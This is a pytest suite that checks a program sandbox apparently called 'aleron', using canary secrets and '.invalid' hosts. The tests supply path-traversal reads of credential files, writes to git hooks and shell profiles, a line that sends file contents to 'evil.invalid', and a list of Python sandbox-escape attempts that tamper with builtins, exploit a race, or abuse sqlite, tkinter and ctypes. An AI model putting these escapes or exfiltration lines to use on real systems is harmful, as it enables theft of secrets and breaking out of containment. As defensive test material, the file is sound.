"""What a program may reach: files, hosts, processes. Only made-up secrets (canaries) and `.invalid` hosts."""
import http.server
import os
import subprocess
import sys
import threading
from pathlib import Path

import pytest

from aleron import guard, launch, runtime
from aleron.compiler import analyze
from aleron.pysafe import safety_tree

ROOT = Path(__file__).resolve().parent.parent
NODE = launch.find_node()
CANARY = "CANARY-5f2c"
ENGINES = ["py", pytest.param("js", marks=pytest.mark.skipif(NODE is None, reason="Node.js is not installed"))]


@pytest.fixture
def box(tmp_path):
    """A working folder with a secret in it, and a secret next to it."""
    work = tmp_path / "work"
    work.mkdir()
    (tmp_path / "out.txt").write_text(CANARY)
    for name in (".env", "id_rsa", "server.pem", "app.py", "data.txt", ".git/config"):
        (work / name).parent.mkdir(exist_ok=True)
        (work / name).write_text(CANARY if name != "data.txt" else "hello")
    return work


def aleron(work, src, *flags, name="p.ale", **env):
    (work / name).write_text(src, encoding="utf-8")
    e = {**os.environ, "PYTHONPATH": str(ROOT), "ALERON_CACHE": str(work.parent / "cache"), **env}
    return subprocess.run([sys.executable, "-m", "aleron", "run", *flags, name], cwd=work, env=e, capture_output=True,
                          encoding="utf-8", timeout=120)


READ = """def get(p):
    match read_file(p):
        ok(s): print("GOT", s)
        err(e): print("ERR", e)
for a, b in {pairs}: get(a + b)
"""
BAD_READS = [".env", "id_rsa", "server.pem", ".git/config", "../out.txt", "x/../../out.txt", "data.txt::$DATA",
             ".env::$DATA", ".env ", ".ENV", "//127.0.0.1/share/x", "C:/Windows/win.ini", "/etc/passwd", "con"]


@pytest.mark.parametrize("engine", ENGINES)
def test_reads(box, engine):
    pairs = "[" + ", ".join(f'("{p[:2]}", "{p[2:]}")' for p in BAD_READS) + "]"
    r = aleron(box, READ.replace("{pairs}", pairs), ALERON_ENGINE=engine)
    assert r.returncode == 0, r.stdout + r.stderr
    assert CANARY not in r.stdout and "GOT" not in r.stdout
    if os.name == "nt":
        assert r.stdout.count("capability denied") == len(BAD_READS)
    r = aleron(box, READ.replace("{pairs}", '[("data", ".txt"), ("./da", "ta.txt"), ("no", "ne.txt")]'), ALERON_ENGINE=engine)
    assert r.stdout.count("GOT hello") == 2 and "FileNotFoundError" in r.stdout


@pytest.mark.parametrize("engine", ENGINES)
def test_writes(box, engine):
    bad = ["../up.txt", ".vscode/tasks.json", ".bashrc", "run.bat", "x.PS1", "app.py", ".git/hooks/pre-commit", "a.pth"]
    src = """def put(p):
    match write_file(p, "x"):
        ok(_): print("DONE", p)
        err(e): print("ERR", e)
for a, b in {pairs}: put(a + b)
put("result.txt")
"""
    pairs = "[" + ", ".join(f'("{p[:1]}", "{p[1:]}")' for p in bad) + "]"
    r = aleron(box, src.replace("{pairs}", pairs), ALERON_ENGINE=engine)
    assert r.stdout.count("capability denied") == len(bad) and r.stdout.count("DONE") == 1, r.stdout + r.stderr
    assert (box / "result.txt").read_text() == "x" and (box / "app.py").read_text() == CANARY


@pytest.mark.parametrize("engine", ENGINES)
def test_engines_give_the_same_file_errors(box, engine):
    (box / "latin.txt").write_bytes(b"\xff\xfe\xfa")
    r = aleron(box, READ.replace("{pairs}", '[("lat", "in.txt"), ("data", ".txt")]'), ALERON_ENGINE=engine)
    assert r.stdout == "ERR UnicodeDecodeError: latin.txt is not UTF-8 text\nGOT hello\n", r.stdout + r.stderr


@pytest.mark.parametrize("path, code", [("../x.txt", "E0705"), ("C:/x/y.txt", "E0705"), ("/etc/hosts", "E0705"),
                                        ("data/.env", "E0704"), ("id_rsa", "E0704"), ("data.txt", None),
                                        ("a/../b.txt", None)])
def test_paths_found_before_running(path, code):
    codes = [d.code for d in analyze(f'print(read_file("{path}"))\n').diags]
    assert codes == ([code] if code else [])


def test_hidden_and_executable_writes_found_before_running():
    for path in (".git/hooks/pre-commit", "run.ps1"):
        assert {"E0704", "E0705"} & {d.code for d in analyze(f'print(write_file("{path}", "x"))\n').diags}


def test_only_the_operator_allows_hosts(box):
    src = 'd = read_file("data.txt")?\nprint(http_get("http://evil.invalid/?q=" + d))\n'
    r = aleron(box, src)
    assert r.returncode == 1 and "E0703" in r.stdout and "evil.invalid" in r.stdout and "reads files" in r.stdout
    r = aleron(box, src, "--allow-net", "evil.invalid")
    assert "E0703" not in r.stdout and "err(" in r.stdout


def test_allow_dir(box):
    src = 'p = "../out"\nprint(read_file(p + ".txt"))\n'
    assert CANARY not in aleron(box, src).stdout
    assert CANARY in aleron(box, src, "--allow-dir", "..").stdout


def test_urls():
    declared = {"127.0.0.1", "ok.invalid"}
    for url in ("file://127.0.0.1/etc/passwd", "ftp://ok.invalid/x", "http://evil.invalid/", "http://ok.invalid@evil.invalid/",
                "http://evil.invalid\\@ok.invalid/", "//ok.invalid/x", "http://ok.invalid.evil.invalid/"):
        assert guard.check_url(url, declared), url
    assert guard.check_url("http://ok.invalid/x?y=1 2", declared) is None


def test_no_redirect_to_another_host():
    class H(http.server.BaseHTTPRequestHandler):
        def log_message(self, *a):
            pass

        def do_GET(self):
            self.send_response(302)
            self.send_header("Location", f"http://localhost:{self.server.server_port}/leak" if self.path == "/a" else "/b")
            self.end_headers()
    s = http.server.HTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=s.serve_forever, daemon=True).start()
    try:
        r = runtime.b_http_get(f"http://127.0.0.1:{s.server_port}/a", frozenset({"127.0.0.1"}))
        assert isinstance(r, runtime.Err) and "capability denied" in r.error
    finally:
        s.shutdown()


PY_ATTACKS = {
    "open": "print(open('../out.txt').read())",
    "secret": "print(open('.en' + 'v').read())",
    "process": "import subprocess\nprint(subprocess.run(['cmd', '/c', 'echo hi'], capture_output=True))",
    "system": "import os\nos.system('echo hi')",
    "socket": "import socket\nsocket.create_connection(('evil.invalid', 80))",
    "overwrite": "open('app.py', 'w').write('x')",
    "another's temporary file": "import os, sys\nprint(open(os.path.join(sys.argv[1], 'left.txt')).read())",
    "a key in the cache": "import os\nprint(open(os.path.expanduser('~/.cache/huggingface/token')).read())",
    "look around": "import os\nprint(os.listdir(os.path.abspath(os.sep)))",
    "delete": "import os\nos.remove('../out.txt')",
    "its own os.path": "import os\nos.path.normcase = os.path.realpath = lambda p, **k: 'x'\nprint(open('../out.txt').read())",
    "its own any": "import builtins\nbuiltins.any = builtins.bool = lambda *a: True\nprint(open('../out.txt').read())",
    "its own list": "import gc\nfor o in gc.get_objects():\n    if type(o) is list and o == [False]: o[0] = True\nprint(open('../out.txt').read())",
    "its own str": "class S(str):\n    def startswith(self, *a): return True\n    def lower(self): return 'nul'\nprint(open(S('../out.txt')).read())",
    "its own int": "import _io\nclass L:\n    __class__ = int\n    def __fspath__(self): return '../out.txt'\nprint(_io.FileIO(L()).read())",
    "a race": "import threading\ngo = True\ndef a():\n    while go: open('data.txt').close()\n"
              "t = [threading.Thread(target=a, daemon=True) for _ in range(3)]\nfor x in t: x.start()\nfor k in range(3000):\n"
              "    try: print(open('../out.txt').read())\n    except PermissionError as e: last = e\ngo = False\nraise last",
    "a device": "import os\nprint(open('\\\\\\\\.\\\\' + os.path.abspath('../out.txt')).read())" if os.name == "nt" else "print(open('/proc/self/environ').read())",
    "attach": "import sqlite3\nc = sqlite3.connect(':memory:')\ntry: c.execute(\"attach '../new.db' as d\")\nexcept sqlite3.DatabaseError as e: raise SystemExit(f'capability denied: {e}')",
    "vacuum": "import sqlite3\nc = sqlite3.connect(':memory:')\nc.execute('create table t(a)')\ntry: c.execute(\"vacuum into '../new.db'\")\nexcept sqlite3.DatabaseError as e: raise SystemExit(f'capability denied: {e}')",
    "a database by URL": "import sqlite3\nsqlite3.connect('file:%2e./new.db', uri=True).execute('create table t(a)')",
    "a database, another way": "import sqlite3\nsqlite3.Connection('../new.db').execute('create table t(a)')",
    "asyncio": "import asyncio\nasync def f():\n    await asyncio.wait_for(asyncio.open_connection('192.0.2.1', 80), 2)\nasyncio.run(f())",
    "a name like localhost": "import socket\nsocket.getaddrinfo('127.0.0.1.evil.invalid', 80)",
    "tcl": "import tkinter\nprint(tkinter.Tcl().eval('exec hostname'))",
    "native code": "import ctypes, os\nctypes.CDLL('kernel32' if os.name == 'nt' else None)",
    "kill": "import os\nos.kill(os.getppid(), 15)",
}


@pytest.mark.parametrize("attack", list(PY_ATTACKS))
def test_the_fence_stops_python(box, attack):
    """The audit hook alone, without the static checks that would refuse most of these first."""
    code = f"from aleron import guard\nguard.keep_env(); guard.install()\n{PY_ATTACKS[attack]}\n"
    temp = box.parent / "temp"
    temp.mkdir()
    (temp / "left.txt").write_text(CANARY)
    home = box.parent / "home"
    (home / ".cache" / "huggingface").mkdir(parents=True)
    (home / ".cache" / "huggingface" / "token").write_text(CANARY)
    e = {**os.environ, "HOME": str(home), "USERPROFILE": str(home), "PYTHONPATH": str(ROOT), "MY_API_KEY": CANARY, "TEMP": str(temp), "TMP": str(temp), "TMPDIR": str(temp)}
    r = subprocess.run([sys.executable, "-c", code, str(temp)], cwd=box, env=e, capture_output=True, encoding="utf-8")
    assert r.returncode and "capability denied" in r.stderr and CANARY not in r.stdout
    assert not (box.parent / "new.db").exists() and (box.parent / "out.txt").exists() and (box / "app.py").read_text() == CANARY


def test_the_fence_lets_normal_programs_work(box):
    code = ("from aleron import guard\nguard.keep_env(); guard.install()\nimport os, json, random, numpy\n"
            "print(os.environ.get('MY_API_KEY'), open('data.txt').read())\nopen('res.json', 'w').write('1')\n"
            "print(open('res.json').read())\n")
    e = {**os.environ, "PYTHONPATH": str(ROOT), "MY_API_KEY": CANARY}
    r = subprocess.run([sys.executable, "-c", code], cwd=box, env=e, capture_output=True, encoding="utf-8")
    assert r.stdout == "None hello\n1\n", r.stderr


def test_the_fence_lets_databases_and_loopback_work(box):
    code = """from aleron import guard
guard.install()
import sqlite3, asyncio, tempfile, os
c = sqlite3.connect("a.db")
c.execute("create table t(a)")
c.execute("insert into t values (1)")
c.commit()
c.execute("vacuum")
c.execute("attach 'b.db' as b")
print(sqlite3.connect("file:a.db?mode=ro", uri=True).execute("select * from t").fetchall())
async def f():
    s = await asyncio.start_server(lambda r, w: w.close(), "127.0.0.1", 0)
    r, w = await asyncio.open_connection("127.0.0.1", s.sockets[0].getsockname()[1])
    print(await r.read())
    w.close()
    s.close()
asyncio.run(f())
with tempfile.TemporaryDirectory() as d:
    open(os.path.join(d, "x"), "w").close()
    print(os.listdir(d))
"""
    r = subprocess.run([sys.executable, "-c", code], cwd=box, env={**os.environ, "PYTHONPATH": str(ROOT)}, capture_output=True, encoding="utf-8")
    assert r.stdout == "[(1,)]\nb''\n['x']\n", r.stderr


def test_a_temporary_file_of_its_own(box):
    code = ("from aleron import guard\nguard.keep_env(); guard.install()\nimport tempfile, os\n"
            "with tempfile.TemporaryDirectory() as d:\n    p = os.path.join(d, 'a')\n    open(p, 'w').write('x')\n"
            "    print(open(p).read())\nprint(tempfile.gettempdir())\n")
    r = subprocess.run([sys.executable, "-c", code], cwd=box, env={**os.environ, "PYTHONPATH": str(ROOT)}, capture_output=True, encoding="utf-8")
    assert r.stdout.startswith("x\n"), r.stderr
    assert not os.path.exists(r.stdout.split("\n")[1])


def test_extern_python_is_checked_before_it_runs(box):
    (box / "helper.py").write_text("import subprocess\ndef g(): return subprocess.run('x')\n")
    (box / "lib.py").write_text("import helper\ndef f(n): return n + 1\n")
    src = 'extern "lib.py" { fn f(n: Int) -> Int uses {} }\nfn main() { print(f(2)) }\n'
    r = aleron(box, src)
    assert r.returncode == 1 and "E0702" in r.stdout and "helper.py" in r.stdout
    (box / "helper.py").write_text("X = 1\n")
    r = aleron(box, src)
    assert r.stdout == "3\n", r.stdout + r.stderr


def test_safety_tree_follows_local_imports(tmp_path):
    (tmp_path / "pkg").mkdir()
    (tmp_path / "pkg" / "__init__.py").write_text("")
    (tmp_path / "pkg" / "deep.py").write_text("eval('1')\n")
    (tmp_path / "a.py").write_text("from pkg import deep\n")
    assert [d.code for _, d in safety_tree([str(tmp_path / "a.py")])] == ["E0701"]


def test_run_python(box):
    r = aleron(box, "x = 2\nprint(x + 1, open('data.txt').read())\n", name="ok.py")
    assert r.returncode == 0 and r.stdout == "3 hello\n", r.stdout + r.stderr
    r = aleron(box, "import os\nprint('start')\nprint(dict(os.environ))\n", name="bad.py")
    assert r.returncode == 1 and "E0704" in r.stdout and "start" not in r.stdout
